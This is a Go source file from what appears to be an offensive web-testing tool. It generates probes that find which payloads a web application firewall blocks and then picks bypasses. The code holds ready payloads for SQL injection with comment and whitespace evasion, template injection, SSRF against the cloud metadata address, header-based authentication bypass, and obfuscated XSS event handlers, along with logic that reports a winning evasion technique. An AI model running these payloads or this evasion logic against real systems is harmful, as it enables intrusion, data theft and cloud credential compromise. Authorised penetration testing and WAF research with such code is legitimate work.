package payload

import (
	"fmt"
	"net/http"
	"strings"
)

// DifferentialProbe defines one controlled oracle input used to map WAF/filter boundaries.
type DifferentialProbe struct {
	ID          string            `json:"id"`
	Label       string            `json:"label"`
	Layer       string            `json:"layer"` // baseline|tag_structure|quote_escape|event_handler|encoding|transport|protocol
	Method      string            `json:"method"`
	ParamIn     string            `json:"param_in"` // query|form|json|header
	Payload     string            `json:"payload"`
	ContentType string            `json:"content_type,omitempty"`
	Headers     map[string]string `json:"headers,omitempty"`
	TokenTested string            `json:"token_tested,omitempty"`
}

// ProbeResult captures the observed HTTP response characteristics for one DifferentialProbe.
type ProbeResult struct {
	Probe         DifferentialProbe `json:"probe"`
	StatusCode    int               `json:"status_code"`
	BodyLen       int               `json:"body_len"`
	ReflectedRaw  bool              `json:"reflected_raw"`
	ReflectedHTML bool              `json:"reflected_html"`
	BlockedByWAF  bool              `json:"blocked_by_waf"`
	WAFVendor     string            `json:"waf_vendor,omitempty"`
	BodySnippet   string            `json:"body_snippet,omitempty"`
}

// BypassOracleReport summarizes which tokens/layers were blocked vs accepted and recommends next steps.
type BypassOracleReport struct {
	DetectedWAF           string              `json:"detected_waf,omitempty"`
	BlockedTokens         []string            `json:"blocked_tokens,omitempty"`
	SurvivingTokens       []string            `json:"surviving_tokens,omitempty"`
	BypassDiscovered      bool                `json:"bypass_discovered"`
	WinningTechnique      string              `json:"winning_technique,omitempty"`
	WinningEncoding       string              `json:"winning_encoding,omitempty"`
	WinningContentType    string              `json:"winning_content_type,omitempty"`
	WinningHeaderTrick    string              `json:"winning_header_trick,omitempty"`
	WinningProbe          *ProbeResult        `json:"winning_probe,omitempty"`
	RecommendedTransforms []string            `json:"recommended_transforms,omitempty"`
	RecommendedPayloads   []AdaptiveCandidate `json:"recommended_payloads,omitempty"`
	Summary               string              `json:"summary"`
}

// BuildDifferentialProbeSet generates a compact, non-destructive token-isolating probe grid
// to discover exact WAF/sanitizer/method/parser rules across Web, API, and Cloud contexts.
func BuildDifferentialProbeSet(domain, vulnClass, baseValue, nonce string) []DifferentialProbe {
	cls := strings.ToLower(strings.TrimSpace(vulnClass))
	dom := strings.ToLower(strings.TrimSpace(domain))
	if nonce == "" {
		nonce = "ax9k2"
	}
	base := strings.TrimSpace(baseValue)
	if base == "" {
		base = "1"
	}

	switch cls {
	case "sqli":
		return []DifferentialProbe{
			{ID: "base", Label: "Baseline clean value", Layer: "baseline", Method: "GET", ParamIn: "query", Payload: base, TokenTested: "baseline"},
			{ID: "sq_only", Label: "Single quote syntax probe", Layer: "quote_escape", Method: "GET", ParamIn: "query", Payload: base + "'", TokenTested: "'"},
			{ID: "bool_plain", Label: "Plain SQL boolean AND 1=1", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: base + "' AND 1=1-- ", TokenTested: "AND 1=1"},
			{ID: "mysql_ver", Label: "MySQL versioned comment split", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: base + "'/*!50000OR*/1=1#", TokenTested: "/*!50000OR*/"},
			{ID: "newline_ws", Label: "Newline comment whitespace swap", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: base + "'%0aOR%0a1=1--%20", TokenTested: "%0aOR%0a"},
			{ID: "post_form", Label: "POST form-urlencoded SQLi probe", Layer: "transport", Method: "POST", ParamIn: "form", Payload: base + "'/*!50000OR*/1=1#", ContentType: "application/x-www-form-urlencoded", TokenTested: "POST_form"},
			{ID: "post_json", Label: "JSON Unicode escaped SQLi probe", Layer: "transport", Method: "POST", ParamIn: "json", Payload: TransformWebPayload(base+"' OR 1=1-- ", "json_unicode"), ContentType: "application/json", TokenTested: "json_unicode"},
		}
	case "ssti":
		a, b := deriveArithmeticFactors(nonce)
		expr := fmt.Sprintf("%d*%d", a, b)
		return []DifferentialProbe{
			{ID: "base", Label: "Baseline clean value", Layer: "baseline", Method: "GET", ParamIn: "query", Payload: "test_" + nonce, TokenTested: "baseline"},
			{ID: "curly", Label: "Jinja/Twig double braces", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: "{{" + expr + "}}", TokenTested: "{{}}"},
			{ID: "dollar", Label: "EL/Freemarker ${...}", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: "${" + expr + "}", TokenTested: "${}"},
			{ID: "erb", Label: "ERB/EJS <%= ... %>", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: "<%= " + expr + " %>", TokenTested: "<%=%>"},
			{ID: "post_form", Label: "POST form SSTI probe", Layer: "transport", Method: "POST", ParamIn: "form", Payload: "{{" + expr + "}}", ContentType: "application/x-www-form-urlencoded", TokenTested: "POST_form"},
		}
	case "ssrf", "cloud_metadata", "cloud":
		return []DifferentialProbe{
			{ID: "base", Label: "Trusted-domain control", Layer: "baseline", Method: "GET", ParamIn: "query", Payload: "https://example.com/" + nonce, TokenTested: "baseline"},
			{ID: "imds_plain", Label: "Plain IMDS IPv4", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: "http://169.254.169.254/latest/meta-data/", TokenTested: "169.254.169.254"},
			{ID: "imds_hex", Label: "Hex IPv4 IMDS", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: "http://0xa9fea9fe/latest/meta-data/", TokenTested: "0xa9fea9fe"},
			{ID: "imds_v6", Label: "IPv6-mapped IMDS", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: "http://[::ffff:169.254.169.254]/latest/meta-data/", TokenTested: "[::ffff:169.254.169.254]"},
			{ID: "loopback_short", Label: "Short loopback 127.1", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: "http://127.1/" + nonce, TokenTested: "127.1"},
		}
	case "auth_bypass", "api":
		if dom == "api" || cls == "auth_bypass" {
			return []DifferentialProbe{
				{ID: "base", Label: "Standard GET request", Layer: "baseline", Method: "GET", ParamIn: "query", Payload: base, TokenTested: "baseline"},
				{ID: "semicolon_path", Label: "Servlet semicolon path param", Layer: "encoding", Method: "GET", ParamIn: "query", Payload: base + ";v=1", TokenTested: ";v=1"},
				{ID: "method_override", Label: "X-HTTP-Method-Override PUT", Layer: "header_override", Method: "POST", ParamIn: "query", Payload: base, Headers: map[string]string{"X-HTTP-Method-Override": "PUT"}, TokenTested: "X-HTTP-Method-Override"},
				{ID: "problem_json", Label: "Alternate JSON Content-Type", Layer: "transport", Method: "POST", ParamIn: "json", Payload: base, ContentType: "application/problem+json", TokenTested: "application/problem+json"},
				{ID: "xff_local", Label: "X-Forwarded-For 127.0.0.1", Layer: "header_override", Method: "GET", ParamIn: "query", Payload: base, Headers: map[string]string{"X-Forwarded-For": "127.0.0.1"}, TokenTested: "X-Forwarded-For"},
			}
		}
	}

	// Default / XSS differential oracle: isolates quote breakout -> benign tag -> script -> onload/onerror -> alternative events -> transport pivot.
	return []DifferentialProbe{
		{ID: "base", Label: "Plain canary reflection", Layer: "baseline", Method: "GET", ParamIn: "query", Payload: "axcanary_" + nonce, TokenTested: "baseline"},
		{ID: "quote_only", Label: "Attribute quote breakout only", Layer: "quote_escape", Method: "GET", ParamIn: "query", Payload: `"axq_` + nonce + `"`, TokenTested: `"`},
		{ID: "benign_tag", Label: "Quote + harmless HTML tag", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: `"><b id="b_` + nonce + `">x</b>`, TokenTested: `<b>`},
		{ID: "script_kw", Label: "Blocked keyword oracle (<script>)", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: `"><script>` + nonce + `</script>`, TokenTested: `<script>`},
		{ID: "onerror_kw", Label: "Blocked attribute oracle (onerror=)", Layer: "tag_structure", Method: "GET", ParamIn: "query", Payload: `"><img src=x onerror=confirm('` + nonce + `')>`, TokenTested: `onerror=`},
		{ID: "ontoggle_alt", Label: "Alternative event (<details ontoggle>)", Layer: "event_handler", Method: "GET", ParamIn: "query", Payload: `"><details open ontoggle="top['con'+'firm']('` + nonce + `')">`, TokenTested: `ontoggle=`},
		{ID: "onfocus_alt", Label: "Alternative event (<input autofocus onfocus>)", Layer: "event_handler", Method: "GET", ParamIn: "query", Payload: `"><input autofocus onfocus="document.title='` + nonce + `'">`, TokenTested: `onfocus=`},
		{ID: "onbegin_svg", Label: "Alternative event (<svg><animate onbegin>)", Layer: "event_handler", Method: "GET", ParamIn: "query", Payload: `"><svg><animate onbegin="document.title='` + nonce + `'" attributeName=x dur=1s>`, TokenTested: `onbegin=`},
		{ID: "post_form_alt", Label: "POST form body transport move", Layer: "transport", Method: "POST", ParamIn: "form", Payload: `"><details open ontoggle="document.title='` + nonce + `'">`, ContentType: "application/x-www-form-urlencoded", TokenTested: `POST_form`},
		{ID: "post_json_esc", Label: "POST JSON unicode escape", Layer: "encoding", Method: "POST", ParamIn: "json", Payload: TransformWebPayload(`"><details open ontoggle="document.title='`+nonce+`'">`, "json_unicode"), ContentType: "application/json", TokenTested: `json_unicode`},
	}
}

// IsLikelyWAFBlock returns true when HTTP status/body resembles an edge WAF or proxy block page.
func IsLikelyWAFBlock(statusCode int, body string) bool {
	if statusCode == http.StatusForbidden || statusCode == http.StatusNotAcceptable || statusCode == http.StatusTooManyRequests || statusCode == 418 || statusCode == 444 || statusCode == 499 {
		return true
	}
	low := strings.ToLower(body)
	for _, sig := range []string{"zugriff verweigert", "access denied", "request blocked", "attention required", "mod_security", "not acceptable", "incapsula", "cloudflare"} {
		if strings.Contains(low, sig) && statusCode >= 400 {
			return true
		}
	}
	return false
}

// AnalyzeBypassResponses inspects differential probe results to pinpoint blocked vs surviving tokens,
// infer whether a filter/WAF bypass was found, and synthesize follow-up adaptive payloads.
func AnalyzeBypassResponses(domain, vulnClass string, baseline ProbeResult, probes []ProbeResult, cspHeader string) BypassOracleReport {
	rep := BypassOracleReport{
		DetectedWAF: baseline.WAFVendor,
	}
	blockedSeen := map[string]bool{}
	survivingSeen := map[string]bool{}

	for _, pr := range probes {
		if pr.WAFVendor != "" && rep.DetectedWAF == "" {
			rep.DetectedWAF = pr.WAFVendor
		}
		tok := strings.TrimSpace(pr.Probe.TokenTested)
		if tok == "" || pr.Probe.Layer == "baseline" {
			continue
		}
		blocked := pr.BlockedByWAF || IsLikelyWAFBlock(pr.StatusCode, pr.BodySnippet)
		if blocked {
			if !blockedSeen[tok] {
				blockedSeen[tok] = true
				rep.BlockedTokens = append(rep.BlockedTokens, tok)
			}
			continue
		}
		if pr.StatusCode > 0 && pr.StatusCode < 400 {
			if !survivingSeen[tok] {
				survivingSeen[tok] = true
				rep.SurvivingTokens = append(rep.SurvivingTokens, tok)
			}
			// Check if an alternative layer/evasion probe actually passed where naive tokens fail or directly survived unescaped.
			isAlternative := pr.Probe.Layer == "event_handler" || pr.Probe.Layer == "encoding" || pr.Probe.Layer == "transport" || pr.Probe.Layer == "header_override"
			if isAlternative && (pr.ReflectedRaw || !pr.BlockedByWAF) {
				if !rep.BypassDiscovered {
					cp := pr
					rep.BypassDiscovered = true
					rep.WinningProbe = &cp
					rep.WinningTechnique = fmt.Sprintf("%s:%s", pr.Probe.Layer, pr.Probe.ID)
					rep.WinningContentType = pr.Probe.ContentType
					if pr.Probe.Layer == "encoding" {
						rep.WinningEncoding = pr.Probe.TokenTested
					}
					for hk, hv := range pr.Probe.Headers {
						rep.WinningHeaderTrick = fmt.Sprintf("%s: %s", hk, hv)
						break
					}
				}
			}
		}
	}

	// Recommend encoding transforms based on what blocked vs what survived
	if blockedSeen["<script>"] || blockedSeen["onerror="] || blockedSeen["\""] {
		rep.RecommendedTransforms = append(rep.RecommendedTransforms, "json_unicode", "double_url", "case_alt")
	}
	if blockedSeen["AND 1=1"] {
		rep.RecommendedTransforms = append(rep.RecommendedTransforms, "sql_versioned", "double_url", "chunked_comment")
	}
	if len(rep.RecommendedTransforms) == 0 {
		rep.RecommendedTransforms = []string{"double_url", "json_unicode", "tab_split"}
	}

	wafArg := rep.DetectedWAF
	if wafArg == "" && len(rep.BlockedTokens) > 0 {
		wafArg = "generic"
	}
	rep.RecommendedPayloads = SynthesizeAdaptivePayloads(AdaptiveSpec{
		VulnClass:      vulnClass,
		WAFVendor:      wafArg,
		CSPHeader:      cspHeader,
		SurvivingChars: strings.Join(rep.SurvivingTokens, ""),
	})

	switch {
	case rep.BypassDiscovered && rep.WinningProbe != nil:
		rep.Summary = fmt.Sprintf(
			"Bypass oracle found passing vector via %s (HTTP %d, token=%s); blocked=[%s], surviving=[%s]",
			rep.WinningTechnique, rep.WinningProbe.StatusCode, rep.WinningProbe.Probe.TokenTested,
			strings.Join(rep.BlockedTokens, ", "), strings.Join(rep.SurvivingTokens, ", "),
		)
	case len(rep.BlockedTokens) > 0:
		rep.Summary = fmt.Sprintf(
			"Target %s blocked=[%s] (WAF=%s) while surviving=[%s]; pivot to transport/encoding/event-handler alternatives",
			domain, strings.Join(rep.BlockedTokens, ", "), wafArg, strings.Join(rep.SurvivingTokens, ", "),
		)
	default:
		rep.Summary = fmt.Sprintf("Differential probe completed (%d probes, %d surviving tokens)", len(probes), len(rep.SurvivingTokens))
	}
	return rep
}
